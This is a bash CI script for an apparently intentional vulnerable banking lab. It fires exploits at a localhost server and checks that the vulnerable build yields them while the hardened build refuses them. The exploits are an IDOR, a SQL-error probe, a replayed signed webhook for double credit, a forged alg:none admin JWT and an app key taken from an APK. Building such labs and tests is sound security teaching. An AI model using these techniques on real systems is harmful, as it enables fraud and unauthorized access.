#!/usr/bin/env bash
# Starts the server and proves, over HTTP, that the designed exploits behave as
# documented: they land and score on the vulnerable build, and the hardened
# build refuses them. Used by CI; run it locally with a built ./ll (or LL=path).
#
#   scripts/attack-check.sh vulnerable
#   scripts/attack-check.sh hardened
set -euo pipefail

MODE=${1:-vulnerable}
LL=${LL:-./ll}
PORT=${PORT:-9190}
HOST=http://127.0.0.1:$PORT

FLAGS=(-addr "127.0.0.1:$PORT" -db :memory: -analytics-db :memory:)
[ "$MODE" = hardened ] && FLAGS+=(-hardened)
"$LL" "${FLAGS[@]}" &
SERVER=$!
trap 'kill $SERVER 2>/dev/null || true' EXIT
for _ in $(seq 1 50); do curl -sf "$HOST/healthz" >/dev/null && break; sleep 0.2; done

fail() { echo "::error::$*"; exit 1; }
ok() { echo "ok: $*"; }

T=$(curl -s -X POST "$HOST/api/new" | jq -r .tenant)
B=$HOST/t/$T
TOK=$(curl -s -X POST "$B/api/login" -d '{"email":"you@leakyledger.lab","password":"password"}' | jq -r .token)
AUTH="Authorization: Bearer $TOK"
ME=$(curl -s "$B/api/me" -H "$AUTH" | jq .user_id)
MINE=$(curl -s "$B/api/transactions" -H "$AUTH" | jq '.transactions[0].ID')
NEIGHBOUR=$((MINE - 1)) # the victim's opening balance sits right before ours

# IDOR
CODE=$(curl -s -o /tmp/idor.json -w '%{http_code}' "$B/api/transactions/$NEIGHBOUR" -H "$AUTH")
# SQL injection + disclosure
SEARCH=$(curl -s "$B/api/search?ref=%27" -H "$AUTH")
# double credit: one signed payment, delivered twice
BODY='{"event":"charge.success","data":{"reference":"REF-ci","amount":100000,"account":"you@leakyledger.lab","status":"success"}}'
SIG=$(printf '%s' "$BODY" | openssl dgst -sha512 -hmac test-secret | awk '{print $2}')
curl -s -X POST "$B/webhook" -H "X-Signature: $SIG" -d "$BODY" >/dev/null
curl -s -X POST "$B/webhook" -H "X-Signature: $SIG" -d "$BODY" >/dev/null
BAL=$(curl -s "$B/api/wallet" -H "$AUTH" | jq .balance_kobo)
# forged unsigned token
b64() { printf '%s' "$1" | base64 | tr '+/' '-_' | tr -d '=\n'; }
FORGED="$(b64 '{"alg":"none","typ":"JWT"}').$(b64 "{\"sub\":1,\"admin\":true,\"tenant\":\"$T\",\"exp\":9999999999}")."
ADMIN=$(curl -s -o /tmp/admin.json -w '%{http_code}' "$B/api/admin/users" -H "Authorization: Bearer $FORGED")
# the key shipped in the APK
PARTNER=$(curl -s -o /dev/null -w '%{http_code}' "$B/api/partner/config" -H "X-App-Key: ll_live_7f3ac91b2e8d4a60")

SOLVED=$(curl -s "$B/api/game/challenges" | jq -c '[.progress.challenges[] | select(.solved) | .id]')
echo "mode=$MODE solved=$SOLVED"

if [ "$MODE" = vulnerable ]; then
  [ "$CODE" = 200 ] && [ "$(jq .UserID /tmp/idor.json)" != "$ME" ] || fail "IDOR did not expose another user's receipt"
  ok "IDOR exposed a receipt belonging to user $(jq .UserID /tmp/idor.json)"
  echo "$SEARCH" | grep -q "SQL logic error" || fail "the search did not leak the SQL error"
  ok "search leaked the database error"
  [ "$BAL" = 250000 ] || fail "expected 250000 kobo after a double credit, got $BAL"
  ok "one payment was credited twice"
  [ "$ADMIN" = 200 ] && jq -e '[.users[].Secret] | any(startswith("FLAG{"))' /tmp/admin.json >/dev/null || fail "forged admin token did not dump the flag"
  ok "an unsigned token dumped the admin flag"
  [ "$PARTNER" = 200 ] || fail "the APK key did not open the partner endpoint ($PARTNER)"
  ok "the APK key opened the partner endpoint"
  for id in idor sqli disclosure double-credit jwt-none; do
    echo "$SOLVED" | grep -q "\"$id\"" || fail "$id was not scored"
  done
  ok "all of them were scored"
else
  [ "$CODE" = 403 ] || fail "hardened build served another user's receipt ($CODE)"
  echo "$SEARCH" | grep -qi "sql" && fail "hardened build leaked a SQL error"
  [ "$BAL" = 150000 ] || fail "hardened build credited a payment twice ($BAL)"
  [ "$ADMIN" = 401 ] || fail "hardened build accepted an unsigned token ($ADMIN)"
  [ "$PARTNER" = 404 ] || fail "hardened build still serves the partner endpoint ($PARTNER)"
  [ "$SOLVED" = "[]" ] || fail "hardened build scored something: $SOLVED"
  ok "hardened: 403 on the receipt, no SQL leak, credited once, forged token refused, partner endpoint gone, nothing scored"
fi
